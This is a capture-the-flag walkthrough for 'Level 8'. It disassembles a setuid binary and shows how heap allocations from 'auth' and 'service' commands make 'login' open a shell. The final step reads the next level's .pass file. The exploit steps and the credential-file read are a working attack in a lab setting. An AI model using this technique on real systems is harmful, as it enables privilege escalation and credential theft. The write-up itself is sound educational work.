# Level 8


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
./level8
```

Then inside the program:
```bash
auth whatever
service0123456789abcdef
login
```

Then inside the given shell:
```bash
cat /home/user/level9/.pass | head -n 1
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 level8 level8   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 level8 level8  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 level8 level8 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 level9 users  6057 Mar  6  2016 level8
> -rw-r--r--+ 1 level8 level8   65 Sep 23  2015 .pass
> -rw-r--r--  1 level8 level8  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `level8` binary:
```bash
gdb -q ./level8
info function
```

> ```asm
> All defined functions:
> 
> Non-debugging symbols:
> 0x080483c4  _init
> 0x08048410  printf
> 0x08048410  printf@plt
> 0x08048420  free
> 0x08048420  free@plt
> 0x08048430  strdup
> 0x08048430  strdup@plt
> 0x08048440  fgets
> 0x08048440  fgets@plt
> 0x08048450  fwrite
> 0x08048450  fwrite@plt
> 0x08048460  strcpy
> 0x08048460  strcpy@plt
> 0x08048470  malloc
> 0x08048470  malloc@plt
> 0x08048480  system
> 0x08048480  system@plt
> 0x08048490  __gmon_start__
> 0x08048490  __gmon_start__@plt
> 0x080484a0  __libc_start_main
> 0x080484a0  __libc_start_main@plt
> 0x080484b0  _start
> 0x080484e0  __do_global_dtors_aux
> 0x08048540  frame_dummy
> 0x08048564  main
> 0x08048740  __libc_csu_init
> 0x080487b0  __libc_csu_fini
> 0x080487b2  __i686.get_pc_thunk.bx
> 0x080487c0  __do_global_ctors_aux
> 0x080487ec  _fini
> ```
> There are no interesting functions here.


#### Step 3:


- Let's analyze the `main` function:
```bash
disas main
```

> ```asm
> Dump of assembler code for function main:
>     0x08048564 <+0>:    push   %ebp
>     0x08048565 <+1>:    mov    %esp,%ebp
>     0x08048567 <+3>:    push   %edi
>     0x08048568 <+4>:    push   %esi
>     0x08048569 <+5>:    and    $0xfffffff0,%esp          ; align stack to 16 bytes
>     0x0804856c <+8>:    sub    $0xa0,%esp                ; allocate 160 bytes (0x20..0x9f for locals/args)
>     0x08048572 <+14>:   jmp    0x8048575 <main+17>
>     0x08048574 <+16>:   nop                              ; loop top target
>     0x08048575 <+17>:   mov    0x8049ab0,%ecx            ; %ecx = service (0x8049ab0)
>     0x0804857b <+23>:   mov    0x8049aac,%edx            ; %edx = auth    (0x8049aac)
>     0x08048581 <+29>:   mov    $0x8048810,%eax           ; %eax = "%p, %p \n"
>     0x08048586 <+34>:   mov    %ecx,0x8(%esp)            ; arg3 = service
>     0x0804858a <+38>:   mov    %edx,0x4(%esp)            ; arg2 = auth
>     0x0804858e <+42>:   mov    %eax,(%esp)               ; arg1 = "%p, %p \n"
>     0x08048591 <+45>:   call   0x8048410 <printf@plt>    ; printf("%p, %p \n", auth, service)
>     0x08048596 <+50>:   mov    0x8049a80,%eax            ; %eax = stdin
>     0x0804859b <+55>:   mov    %eax,0x8(%esp)            ; arg3 = stdin
>     0x0804859f <+59>:   movl   $0x80,0x4(%esp)           ; arg2 = 0x80 (128 bytes)
>     0x080485a7 <+67>:   lea    0x20(%esp),%eax           ; %eax = &buf[0] (at esp+0x20)
>     0x080485ab <+71>:   mov    %eax,(%esp)               ; arg1 = buf
>     0x080485ae <+74>:   call   0x8048440 <fgets@plt>     ; fgets(buf, 0x80, stdin)
>     0x080485b3 <+79>:   test   %eax,%eax
>     0x080485b5 <+81>:   je     0x804872c <main+456>      ; if fgets == NULL (EOF), exit loop -> return 0
>     0x080485bb <+87>:   lea    0x20(%esp),%eax
>     0x080485bf <+91>:   mov    %eax,%edx                 ; %edx = buf
>     0x080485c1 <+93>:   mov    $0x8048819,%eax           ; %eax = "auth "
>     0x080485c6 <+98>:   mov    $0x5,%ecx                 ; compare 5 bytes
>     0x080485cb <+103>:  mov    %edx,%esi
>     0x080485cd <+105>:  mov    %eax,%edi
>     0x080485cf <+107>:  repz cmpsb %es:(%edi),%ds:(%esi) ; strncmp(buf, "auth ", 5)
>     0x080485d1 <+109>:  seta   %dl
>     0x080485d4 <+112>:  setb   %al
>     0x080485d7 <+115>:  mov    %edx,%ecx
>     0x080485d9 <+117>:  sub    %al,%cl
>     0x080485db <+119>:  mov    %ecx,%eax
>     0x080485dd <+121>:  movsbl %al,%eax
>     0x080485e0 <+124>:  test   %eax,%eax
>     0x080485e2 <+126>:  jne    0x8048642 <main+222>      ; if != 0, skip "auth " branch
>     0x080485e4 <+128>:  movl   $0x4,(%esp)               ; arg1 = 4
>     0x080485eb <+135>:  call   0x8048470 <malloc@plt>    ; malloc(4)
>     0x080485f0 <+140>:  mov    %eax,0x8049aac            ; auth = malloc(4)
>     0x080485f5 <+145>:  mov    0x8049aac,%eax
>     0x080485fa <+150>:  movl   $0x0,(%eax)               ; *(int *)auth = 0 (auth[0..3] = '\0')
>     0x08048600 <+156>:  lea    0x20(%esp),%eax
>     0x08048604 <+160>:  add    $0x5,%eax                 ; %eax = buf + 5 (username after "auth ")
>     0x08048607 <+163>:  movl   $0xffffffff,0x1c(%esp)
>     0x0804860f <+171>:  mov    %eax,%edx
>     0x08048611 <+173>:  mov    $0x0,%eax
>     0x08048616 <+178>:  mov    0x1c(%esp),%ecx
>     0x0804861a <+182>:  mov    %edx,%edi
>     0x0804861c <+184>:  repnz scas %es:(%edi),%al        ; scan for '\0' to compute strlen(buf + 5)
>     0x0804861e <+186>:  mov    %ecx,%eax
>     0x08048620 <+188>:  not    %eax
>     0x08048622 <+190>:  sub    $0x1,%eax                 ; %eax = strlen(buf + 5)
>     0x08048625 <+193>:  cmp    $0x1e,%eax                ; compare strlen with 30 (0x1e)
>     0x08048628 <+196>:  ja     0x8048642 <main+222>      ; if strlen > 30, skip strcpy
>     0x0804862a <+198>:  lea    0x20(%esp),%eax
>     0x0804862e <+202>:  lea    0x5(%eax),%edx            ; %edx = buf + 5
>     0x08048631 <+205>:  mov    0x8049aac,%eax            ; %eax = auth
>     0x08048636 <+210>:  mov    %edx,0x4(%esp)            ; arg2 = buf + 5
>     0x0804863a <+214>:  mov    %eax,(%esp)               ; arg1 = auth (only 4 bytes allocated!)
>     0x0804863d <+217>:  call   0x8048460 <strcpy@plt>    ; strcpy(auth, buf + 5) -> heap overflow up to 30 bytes!
>     0x08048642 <+222>:  lea    0x20(%esp),%eax
>     0x08048646 <+226>:  mov    %eax,%edx                 ; %edx = buf
>     0x08048648 <+228>:  mov    $0x804881f,%eax           ; %eax = "reset"
>     0x0804864d <+233>:  mov    $0x5,%ecx                 ; compare 5 bytes
>     0x08048652 <+238>:  mov    %edx,%esi
>     0x08048654 <+240>:  mov    %eax,%edi
>     0x08048656 <+242>:  repz cmpsb %es:(%edi),%ds:(%esi) ; strncmp(buf, "reset", 5)
>     0x08048658 <+244>:  seta   %dl
>     0x0804865b <+247>:  setb   %al
>     0x0804865e <+250>:  mov    %edx,%ecx
>     0x08048660 <+252>:  sub    %al,%cl
>     0x08048662 <+254>:  mov    %ecx,%eax
>     0x08048664 <+256>:  movsbl %al,%eax
>     0x08048667 <+259>:  test   %eax,%eax
>     0x08048669 <+261>:  jne    0x8048678 <main+276>      ; if != 0, skip "reset" branch
>     0x0804866b <+263>:  mov    0x8049aac,%eax            ; %eax = auth
>     0x08048670 <+268>:  mov    %eax,(%esp)               ; arg1 = auth
>     0x08048673 <+271>:  call   0x8048420 <free@plt>      ; free(auth) (note: auth pointer is NOT zeroed)
>     0x08048678 <+276>:  lea    0x20(%esp),%eax
>     0x0804867c <+280>:  mov    %eax,%edx                 ; %edx = buf
>     0x0804867e <+282>:  mov    $0x8048825,%eax           ; %eax = "service"
>     0x08048683 <+287>:  mov    $0x6,%ecx                 ; compare 6 bytes ("servic")
>     0x08048688 <+292>:  mov    %edx,%esi
>     0x0804868a <+294>:  mov    %eax,%edi
>     0x0804868c <+296>:  repz cmpsb %es:(%edi),%ds:(%esi) ; strncmp(buf, "service", 6)
>     0x0804868e <+298>:  seta   %dl
>     0x08048691 <+301>:  setb   %al
>     0x08048694 <+304>:  mov    %edx,%ecx
>     0x08048696 <+306>:  sub    %al,%cl
>     0x08048698 <+308>:  mov    %ecx,%eax
>     0x0804869a <+310>:  movsbl %al,%eax
>     0x0804869d <+313>:  test   %eax,%eax
>     0x0804869f <+315>:  jne    0x80486b5 <main+337>      ; if != 0, skip "service" branch
>     0x080486a1 <+317>:  lea    0x20(%esp),%eax
>     0x080486a5 <+321>:  add    $0x7,%eax                 ; %eax = buf + 7 (argument after "service")
>     0x080486a8 <+324>:  mov    %eax,(%esp)               ; arg1 = buf + 7
>     0x080486ab <+327>:  call   0x8048430 <strdup@plt>    ; strdup(buf + 7) -> allocates on heap
>     0x080486b0 <+332>:  mov    %eax,0x8049ab0            ; service = strdup(buf + 7)
>     0x080486b5 <+337>:  lea    0x20(%esp),%eax
>     0x080486b9 <+341>:  mov    %eax,%edx                 ; %edx = buf
>     0x080486bb <+343>:  mov    $0x804882d,%eax           ; %eax = "login"
>     0x080486c0 <+348>:  mov    $0x5,%ecx                 ; compare 5 bytes
>     0x080486c5 <+353>:  mov    %edx,%esi
>     0x080486c7 <+355>:  mov    %eax,%edi
>     0x080486c9 <+357>:  repz cmpsb %es:(%edi),%ds:(%esi) ; strncmp(buf, "login", 5)
>     0x080486cb <+359>:  seta   %dl
>     0x080486ce <+362>:  setb   %al
>     0x080486d1 <+365>:  mov    %edx,%ecx
>     0x080486d3 <+367>:  sub    %al,%cl
>     0x080486d5 <+369>:  mov    %ecx,%eax
>     0x080486d7 <+371>:  movsbl %al,%eax
>     0x080486da <+374>:  test   %eax,%eax
>     0x080486dc <+376>:  jne    0x8048574 <main+16>       ; if != 0, loop back to <main+16>
>     0x080486e2 <+382>:  mov    0x8049aac,%eax            ; %eax = auth
>     0x080486e7 <+387>:  mov    0x20(%eax),%eax           ; %eax = *(int *)(auth + 0x20) (offset +32 from auth)
>     0x080486ea <+390>:  test   %eax,%eax
>     0x080486ec <+392>:  je     0x80486ff <main+411>      ; if *(auth + 0x20) == 0, print "Password:\n"
>     0x080486ee <+394>:  movl   $0x8048833,(%esp)           ; arg1 = "/bin/sh"
>     0x080486f5 <+401>:  call   0x8048480 <system@plt>    ; system("/bin/sh")
>     0x080486fa <+406>:  jmp    0x8048574 <main+16>       ; loop back to <main+16>
>     0x080486ff <+411>:  mov    0x8049aa0,%eax            ; %eax = stdout
>     0x08048704 <+416>:  mov    %eax,%edx                 ; arg4 = stdout
>     0x08048706 <+418>:  mov    $0x804883b,%eax           ; arg1 = "Password:\n"
>     0x0804870b <+423>:  mov    %edx,0xc(%esp)
>     0x0804870f <+427>:  movl   $0xa,0x8(%esp)            ; arg3 = 10 (strlen("Password:\n"))
>     0x08048717 <+435>:  movl   $0x1,0x4(%esp)            ; arg2 = 1
>     0x0804871f <+443>:  mov    %eax,(%esp)
>     0x08048722 <+446>:  call   0x8048450 <fwrite@plt>    ; fwrite("Password:\n", 1, 10, stdout)
>     0x08048727 <+451>:  jmp    0x8048574 <main+16>       ; loop back to <main+16>
>     0x0804872c <+456>:  nop
>     0x0804872d <+457>:  mov    $0x0,%eax                 ; return 0
>     0x08048732 <+462>:  lea    -0x8(%ebp),%esp
>     0x08048735 <+465>:  pop    %esi
>     0x08048736 <+466>:  pop    %edi
>     0x08048737 <+467>:  pop    %ebp
>     0x08048738 <+468>:  ret    
> End of assembler dump.
> ```


#### Step 4:

The main is waiting for the user to input a command. The commands are:
- `auth <name>`: allocates 4 bytes for `auth` and if given, sets it to `name` if it is less or equal to 30 bytes.
- `reset`: frees the `auth` string.
- `service<name>`: does a `strdup` of `name` and stores it in the global variable `service`.
- `login`: checks if the `auth[32] != 0`. If it is true, it calls `system("/bin/sh")`. If it is not, it will print "Password:\n" and loop.

So the plan is to:
1. Start the program:
  ```bash
  ./level8
  ```
  > ```
  > (nil), (nil) 
  > ```
2. Use the `auth` command to allocate a first time to avoid segfaults.
  ```bash
  auth whatever
  ```
  > ```
  > 0x804a008, (nil)
  > ```
  > We have the address of `auth` now.
3. Use the `service` command to allocate a new chunk for `service`. `strdup` will allocate a new chunk just after the 4 bytes allocated for `auth` just before.<br>
  The allocation is 16 bytes aligned, so we need at least 2 blocks to overflow until `auth[32]`.<br>
  We can either:
  - Use a 16 bytes string for `service` (16 bytes + `\0` = 17 bytes, so it will allocate 32 bytes):
    ```bash
    service0123456789abcdef
    ```
    > ```
    > 0x804a008, 0x804a018
    > ```
  - Or repeat the `service` command twice (it is 2 times: `\0` = 1 byte, so 16-byte allocation --> 32 bytes in total):
    ```bash
    service
    service
    ```
    > ```
    > 0x804a008, 0x804a018
    > 0x804a008, 0x804a028
    > ```
4. Use the `login` command to enter the shell.
  ```bash
  login
  ```
  > ```
  > $ 
  > ```


#### Step 5:

- Get the flag:
```bash
cat /home/user/level9/.pass
```


<br>

[[<<]](/level7/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/level9/walkthrough.md)
